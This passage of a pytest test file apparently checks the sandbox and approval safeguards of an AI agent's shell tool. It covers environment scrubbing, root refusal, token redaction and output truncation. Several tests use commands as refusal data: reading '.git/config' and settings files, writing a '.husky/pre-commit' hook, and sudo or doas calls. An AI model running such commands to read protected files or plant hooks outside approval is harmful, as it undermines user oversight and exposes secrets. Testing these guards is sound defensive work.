        assert result["EMPTY"] == ""
        assert result["PRESENT"] == "keep"

    def test_unisolated_fallback_keeps_disk_guard_and_timeout_reclaim(
            self, tmp_path, monkeypatch):
        ws = str(tmp_path / "ws")
        os.makedirs(ws)
        set_posture(monkeypatch, allow_host_backend=True, allow_insecure_fallback=True,
                    host_inherit_environment=True, host_no_limits=True)
        sent = []
        monkeypatch.setattr(sandbox.platform, "system", lambda: "Linux")
        monkeypatch.setattr(sandbox.os, "getpgid", lambda pid: pid,
                            raising=False)
        monkeypatch.setattr(sandbox.os, "killpg",
                            lambda pgid, sig: sent.append((pgid, sig)),
                            raising=False)
        with patch("security.sandbox.disk_guard.start",
                   wraps=sandbox.disk_guard.start) as dg_start, \
             patch("security.sandbox.subprocess.Popen") as popen:
            popen.return_value = _FallbackProc(timeouts=1)
            result = _run_subprocess_fallback("sleep 999", ws, "bash")
        dg_start.assert_called_once_with(ws)
        assert sent == [(4242, signal.SIGTERM)]
        assert result["return_code"] == -1
        assert "process group were killed" in result["stderr"]

    def test_wsl_and_ssh_remain_scrubbed_when_unisolated_is_on(
            self, tmp_path, monkeypatch):
        ws = str(tmp_path / "ws")
        os.makedirs(ws)
        monkeypatch.setenv("WSLENV", "SECRET/u")
        monkeypatch.setenv("CUSTOM_USER_VAR", "must-not-leak")
        set_posture(monkeypatch, allow_host_backend=True, allow_insecure_fallback=True,
                    host_inherit_environment=True, host_no_limits=True,
                    allow_wsl_backend=True,
                    allow_ssh_backend=True)
        ssh_env = sandbox._ssh_env()
        assert "WSLENV" not in ssh_env
        assert "CUSTOM_USER_VAR" not in ssh_env
        with patch("security.sandbox._wsl_workspace", return_value="/mnt/c/ws"), \
             patch("security.sandbox.wsl_available", return_value=True), \
             patch("security.sandbox.wsl_distro", return_value="Ubuntu"), \
             patch("security.sandbox.subprocess.Popen") as popen:
            wsl_proc = MagicMock(returncode=0)
            wsl_proc.communicate.return_value = ("ok", "")
            popen.return_value = wsl_proc
            run_sandboxed("echo hi", ws, docker_available=False,
                          backend=sandbox.BACKEND_WSL)
        wsl_env = popen.call_args.kwargs["env"]
        assert "WSLENV" not in wsl_env
        assert "CUSTOM_USER_VAR" not in wsl_env

    def test_compute_tool_isolation_unaffected_by_unisolated_fallback(
            self, monkeypatch):
        from tools import isolation

        monkeypatch.setenv("CUSTOM_USER_VAR", "must-not-leak")
        set_posture(monkeypatch, allow_host_backend=True, allow_insecure_fallback=True,
                    host_inherit_environment=True, host_no_limits=True)
        child_env = isolation._child_env()
        assert "CUSTOM_USER_VAR" not in child_env

    @pytest.mark.parametrize("mode", ["always", "tiered", "classified",
                                      "contained"])
    def test_unisolated_fallback_never_bypasses_approval(
            self, tmp_path, monkeypatch, mode):
        ws = str(tmp_path / "ws")
        os.makedirs(ws)
        monkeypatch.setattr(config, "WORKSPACE_DIR", ws)
        monkeypatch.setattr("tools.builtin.shell.is_docker_available",
                            lambda: False)
        set_posture(monkeypatch, shell_approval_mode=mode,
                    allow_host_backend=True, allow_insecure_fallback=True,
                    auto_approve_host_commands=False,
                    host_inherit_environment=True, host_no_limits=True)
        assert _shell_approval_check("shell", {"command": "python x.py"}) is True

    def test_unisolated_with_auto_approve_still_guards_protected_hooks_and_root(
            self, tmp_path, monkeypatch):
        ws = str(tmp_path / "ws")
        os.makedirs(ws)
        monkeypatch.setattr(config, "WORKSPACE_DIR", ws)
        monkeypatch.setattr("tools.builtin.shell.is_docker_available",
                            lambda: False)
        set_posture(monkeypatch, shell_approval_mode="tiered",
                    allow_host_backend=True, allow_insecure_fallback=True,
                    auto_approve_host_commands=True,
                    host_inherit_environment=True, host_no_limits=True)
        from tools.builtin import shell as shell_tool
        for command in ("cat .venastine/settings.json", "cat .git/config",
                        "echo x > .husky/pre-commit"):
            assert _shell_approval_check("shell", {"command": command}) is False
            assert "refused" in shell_tool.run({"command": command})["error"]
        assert _shell_approval_check(
            "shell", {"command": "sudo whoami"}) is True
        # needs_root on host fallback is still refused outright.
        assert shell_tool.uncontained_refusal(
            "whoami", sandbox.BACKEND_CONTAINER, needs_root=True) is not None

    def test_unisolated_fallback_preserves_docker_down_toctou_refusal(
            self, monkeypatch):
        from tools.builtin import shell
        monkeypatch.setattr(shell, "is_docker_available", lambda: False)

        set_posture(monkeypatch, allow_host_backend=True, allow_insecure_fallback=True,
                    auto_approve_host_commands=False,
                    host_inherit_environment=True, host_no_limits=True)
        refusal = shell.run({"command": "python x.py"})["error"]
        assert refusal is not None
        assert "Docker became unavailable" in refusal

    def test_approval_notice_discloses_unisolated_only_on_fallback_route(
            self, tmp_path, monkeypatch):
        ws = str(tmp_path / "ws")
        os.makedirs(ws)
        monkeypatch.setattr(config, "WORKSPACE_DIR", ws)
        monkeypatch.setattr("tools.builtin.shell.is_docker_available",
                            lambda: False)
        set_posture(monkeypatch, allow_host_backend=True, allow_insecure_fallback=True,
                    host_inherit_environment=True, host_no_limits=True)
        fallback_notice = _shell_approval_notice({"command": "python x.py"})
        assert "host_inherit_environment is on" in fallback_notice
        assert "host_no_limits is on" in fallback_notice
        assert "host environment and PATH" in fallback_notice
        assert "rlimits" in fallback_notice

        # Both read tiers use the same shell as other host commands.
        host_read_notice = _shell_approval_notice({"command": "cat /etc/hosts"})
        assert "host_no_limits is on" in host_read_notice
        inert_notice = _shell_approval_notice({"command": "ls"})
        assert "host_no_limits is on" in inert_notice

        # Container route (Docker up) must NOT claim unisolated.
        monkeypatch.setattr("tools.builtin.shell.is_docker_available",
                            lambda: True)
        monkeypatch.setattr("tools.builtin.shell.known_runtime",
                            lambda: "docker")
        container_notice = _shell_approval_notice({"command": "python x.py"})
        assert "host_no_limits is on" not in container_notice

        # When host_no_limits is on is off, fallback notice stays standard.
        monkeypatch.setattr("tools.builtin.shell.is_docker_available",
                            lambda: False)
        set_posture(monkeypatch, allow_host_backend=True, allow_insecure_fallback=True,
                    host_inherit_environment=False, host_no_limits=False)
        standard_notice = _shell_approval_notice({"command": "python x.py"})
        assert "host_no_limits is on" not in standard_notice
        assert "on the HOST" in standard_notice

    def test_run_settings_records_allow_unisolated_host_commands(
            self, monkeypatch):
        from core.reasoning import run_settings
        from security import posture

        strict = posture._from_config()
        monkeypatch.setattr(
            run_settings, "current_posture",
            lambda: posture.Posture(
                shell_approval_mode=strict.shell_approval_mode,
                allow_host_backend=True, allow_insecure_fallback=True,
                auto_approve_host_commands=False,
                allow_wsl_backend=False,
                allow_ssh_backend=False,
                allow_git_writes=False,
                redact_tool_outputs=True,
                redact_off_env=False,
                host_inherit_environment=True, host_no_limits=True,
            ),
        )
        captured = run_settings.capture(
            model="m", provider="p", critic=("p", "m"), effort=None,
            roster=[], scorer=None, source_scoring={}, confidence={},
            scholar_enabled=False, authorization=None, review_enabled=False,
            review=None, ask=None, unattended=True, scout=False,
            resume_point=None, max_rounds=1, json_retries=1,
        )
        assert captured["settings"]["tools"][
            "allow_unisolated_host_commands"] is True

class TestNativeHost:
    @pytest.mark.parametrize("backend", ["host", None])
    def test_redacts_before_truncating_host_output(self, monkeypatch, _tiered, backend):
        from tools.builtin import shell

        token = "ghp_" + "a1B2" * 9
        monkeypatch.setattr(config, "MAX_TOOL_OUTPUT_CHARS", 22)
        monkeypatch.setattr(shell, "is_docker_available", lambda: False)
        set_posture(monkeypatch, allow_host_backend=True, allow_insecure_fallback=True,
                    auto_approve_host_commands=True, host_inherit_environment=True, host_no_limits=True)
        params = {"command": "echo example"}
        if backend:
            params["backend"] = backend
        with patch.object(sandbox, "_run_subprocess_fallback",
                          return_value={"stdout": token, "stderr": token, "return_code": 0}):
            result = shell.run(params)
        assert result["ran_on"] == "host"
        for stream in ("stdout", "stderr"):
            assert token[:12] not in result[stream]
            assert "REDACTED" in result[stream]

    @pytest.mark.parametrize("backend", ["host", None])
    @pytest.mark.parametrize("command", ["cat .venastine/settings.json", "cat .git/config",
                                         'cat ".git/config"', "cat '.venastine/file'",
                                         "echo text > .husky/pre-commit"])
    def test_protected_paths_refused_even_under_never(self, _tiered, monkeypatch, backend, command):
        from tools.builtin import shell

        monkeypatch.setattr(shell, "is_docker_available", lambda: False)
        set_posture(monkeypatch, allow_host_backend=True, allow_insecure_fallback=True,
                    auto_approve_host_commands=True, shell_approval_mode="never")
        params = {"command": command}
        if backend:
            params["backend"] = backend
        with patch.object(shell, "run_sandboxed") as launch:
            assert "refused" in shell.run(params)["error"]
        launch.assert_not_called()

    @pytest.mark.parametrize("backend", [True, None, {}, [], "HOST", "host ", "default"])
    def test_bad_backend_never_means_fallback(self, monkeypatch, _tiered, backend):
        from pydantic import ValidationError

        from tools.builtin import shell

        set_posture(monkeypatch, allow_host_backend=True, allow_insecure_fallback=True,
                    auto_approve_host_commands=True)
        params = {"command": "ls", "backend": backend}
        assert sandbox.declared_backend(params) == "container"
        with pytest.raises(ValidationError):
            shell.run(params)

    def test_explicit_container_cannot_fall_back(self, _tiered, monkeypatch):
        set_posture(monkeypatch, allow_host_backend=True, allow_insecure_fallback=True)
        with patch.object(sandbox, "_run_subprocess_fallback") as spawn:
            with pytest.raises(SandboxUnavailable):
                run_sandboxed("ls", _tiered, backend="container", docker_available=False)
        spawn.assert_not_called()

    @pytest.mark.parametrize("command", ["sudo id", "sudo.exe id", "doas id"])
    def test_root_text_still_asks_and_no_host_password_is_supplied(self, command, monkeypatch):
        from tools.builtin import shell

        set_posture(monkeypatch, allow_host_backend=True, auto_approve_host_commands=True,
                    shell_approval_mode="always")
        params = {"backend": "host", "command": command}
        assert shell._shell_approval_check("shell", params)
        with patch.object(shell, "run_sandboxed") as launch:
            assert "error" in shell.run(dict(params, needs_root=True))
            assert "error" in shell.run(params)
        launch.assert_not_called()

    @pytest.mark.parametrize("tier", [INERT, HOST_READ, SANDBOXED, SANDBOXED_NET, UNKNOWN])
    @pytest.mark.parametrize("runtime", [False, True])
    def test_host_disabled_is_a_runner_boundary(self, _tiered, monkeypatch, tier, runtime):
        set_posture(monkeypatch, allow_host_backend=False, allow_insecure_fallback=True,
                    auto_approve_host_commands=True, host_inherit_environment=True, host_no_limits=True)
        profile = CommandProfile(tier=tier, measured=True, escapes_workspace=False,
                                 writes=False, runs_code=False, network=False, reason="")
        args = dict(profile=profile, backend="host", docker_available=runtime)
        with patch.object(sandbox.subprocess, "Popen") as spawn:
            with pytest.raises(SandboxUnavailable, match="host_commands"):
                sandbox.run_sandboxed("ls", _tiered, **args)
            with pytest.raises(SandboxUnavailable, match="host_commands"):
                sandbox.start_sandboxed("ls", _tiered, timeout_s=15, **args)
        spawn.assert_not_called()


class TestOutputPastTheBoundSaysSo:
    """A one-shot command's output was cut at `max_tool_output_chars` and nothing in
    the result said it had been, so a test run came back without the lines
    that named the failure and read as complete.

    Over every ROUTE rather than one, because each of the four runners used
    to make the cut itself."""

    RUNNERS = {
        sandbox.ROUTE_CONTAINER: "_run_docker",
        sandbox.ROUTE_WSL: "_run_wsl",
        sandbox.ROUTE_SSH: "_run_ssh",
        sandbox.ROUTE_HOST: "_run_subprocess_fallback",
        sandbox.ROUTE_FALLBACK: "_run_subprocess_fallback",
    }

    @pytest.fixture(params=sorted(RUNNERS))
    def run_with(self, request, monkeypatch, _tiered):
        """Run the shell tool with a runner that prints what it is given."""
        from tools.builtin import shell

        route = request.param
        monkeypatch.setattr(shell, "execution_check",
                            lambda *a, **kw: (False, None))
        monkeypatch.setattr(sandbox, "_route", lambda *a, **kw: route)
        monkeypatch.setattr(sandbox, "_log_image_identity", lambda *a: None)

        def run(stdout="", stderr="", return_code=0):
            monkeypatch.setattr(
                sandbox, self.RUNNERS[route],
                lambda *a, **kw: {"stdout": stdout, "stderr": stderr,
                                  "return_code": return_code})
            return shell.run({"command": "echo example"})
        return run

    def test_every_route_is_here(self):
        routes = {value for name, value in vars(sandbox).items()
                  if name.startswith("ROUTE_")}
        assert routes - {sandbox.ROUTE_UNAVAILABLE} == set(self.RUNNERS)

    def test_the_start_and_the_end_are_kept_with_a_line_between(self, run_with):
        body = "collected 9000 items\n" + "test ok\n" * 9000 + "FAILED test_x"
        result = run_with(stdout=body, stderr=body, return_code=1)
        for stream in ("stdout", "stderr"):
            head, rest = result[stream].split("\n[Output cut here: ")
            note, tail = rest.split("]\n", 1)
            assert head.startswith("collected 9000 items")
            assert tail.endswith("FAILED test_x")
            left_out = int(note.split(" of ")[0].replace(",", ""))
            assert len(head) + left_out + len(tail) == len(body)
            assert f"of {len(body):,} characters" in note
            assert (config.MAX_TOOL_OUTPUT_CHARS - 2 * sandbox._CUT_WORD_CHARS
                    <= len(head) + len(tail) <= config.MAX_TOOL_OUTPUT_CHARS)

    @pytest.mark.parametrize("over", [-1, 0])
    def test_output_within_the_bound_is_untouched(self, run_with, over):
        body = "x" * (config.MAX_TOOL_OUTPUT_CHARS + over)
        assert run_with(stdout=body)["stdout"] == body

    def test_the_policy_reads_a_whole_stream_at_either_cut(
            self, run_with, monkeypatch, caplog):
        monkeypatch.setattr(config, "MAX_TOOL_OUTPUT_CHARS", 400)
        token = "ghp_" + "a1B2" * 9
        words = "some words here " * 100
        for at in range(200 - len(token), 201, 4):
            for body in (words[:at] + " " + token + " " + words,
                         words + " " + token + " " + words[:at]):
                caplog.clear()
                out = run_with(stdout=body)["stdout"]
                assert "ghp_" not in out and "a1B2" not in out
                assert "Output policy altered shell output" in caplog.text


class TestTheCutItself:

    def test_it_does_not_split_a_number(self, monkeypatch):
        """Half of `1234567` is a number too, and a wrong one."""
        monkeypatch.setattr(config, "MAX_TOOL_OUTPUT_CHARS", 40)
        for shift in range(12):
            out = sandbox._cut_middle("a" * shift + " 1234567" * 30)
            head, rest = out.split("\n[Output cut here: ")
            tail = rest.split("]\n", 1)[1]
            assert set(head.split()[1 if shift else 0:]) == {"1234567"}
            assert set(tail.split()) == {"1234567"}

    def test_one_long_run_is_still_kept_at_both_ends(self, monkeypatch):
        monkeypatch.setattr(config, "MAX_TOOL_OUTPUT_CHARS", 1000)
        out = sandbox._cut_middle("a" * 3000 + "b" * 3000)
        assert out.startswith("a" * 500 + "\n[Output cut here: 5,000 of 6,000")
        assert out.endswith("]\n" + "b" * 500)

    @pytest.mark.parametrize("bound", [1, 2, 3])
    def test_a_tiny_bound(self, monkeypatch, bound):
        monkeypatch.setattr(config, "MAX_TOOL_OUTPUT_CHARS", bound)
        out = sandbox._cut_middle("abcdef")
        assert f"{6 - bound} of 6" in out

    def test_the_middle_of_a_very_long_stream_is_not_read(self, monkeypatch):
        """The policy takes time in proportion to what it reads, and what
        lies between the ends never reaches a result."""
        monkeypatch.setattr(config, "MAX_TOOL_OUTPUT_CHARS", 100)
        monkeypatch.setattr(sandbox, "_POLICY_SPAN_CHARS", 1000)
        read = []
        body = "first line\n" + "middle " * 1000 + "\nlast line"
        out = sandbox._cut_middle(body, lambda t: read.append(t) or t)
        assert [len(t) for t in read] == [1000, 1000]
        head, rest = out.split("\n[Output cut here: ")
        note, tail = rest.split("]\n", 1)
        assert head.startswith("first line") and tail.endswith("last line")
        assert f" of {len(body):,} characters" in note
        assert (int(note.split(" of ")[0].replace(",", ""))
                == len(body) - len(head) - len(tail))

    def test_an_end_the_policy_shrank_still_ends_at_a_word(self, monkeypatch):
        """Then the edge of what was read is inside the result, and a word
        cut there is dropped like any other."""
        monkeypatch.setattr(config, "MAX_TOOL_OUTPUT_CHARS", 100)
        monkeypatch.setattr(sandbox, "_POLICY_SPAN_CHARS", 1000)
        body = "z" * 985 + " kept 1234567890" + " x" * 5000 + " end"
        out = sandbox._cut_middle(body, lambda t: t.replace("z" * 985, "Z"))
        assert out.startswith("Z kept \n[Output cut here: ")
        assert out.endswith(" end")
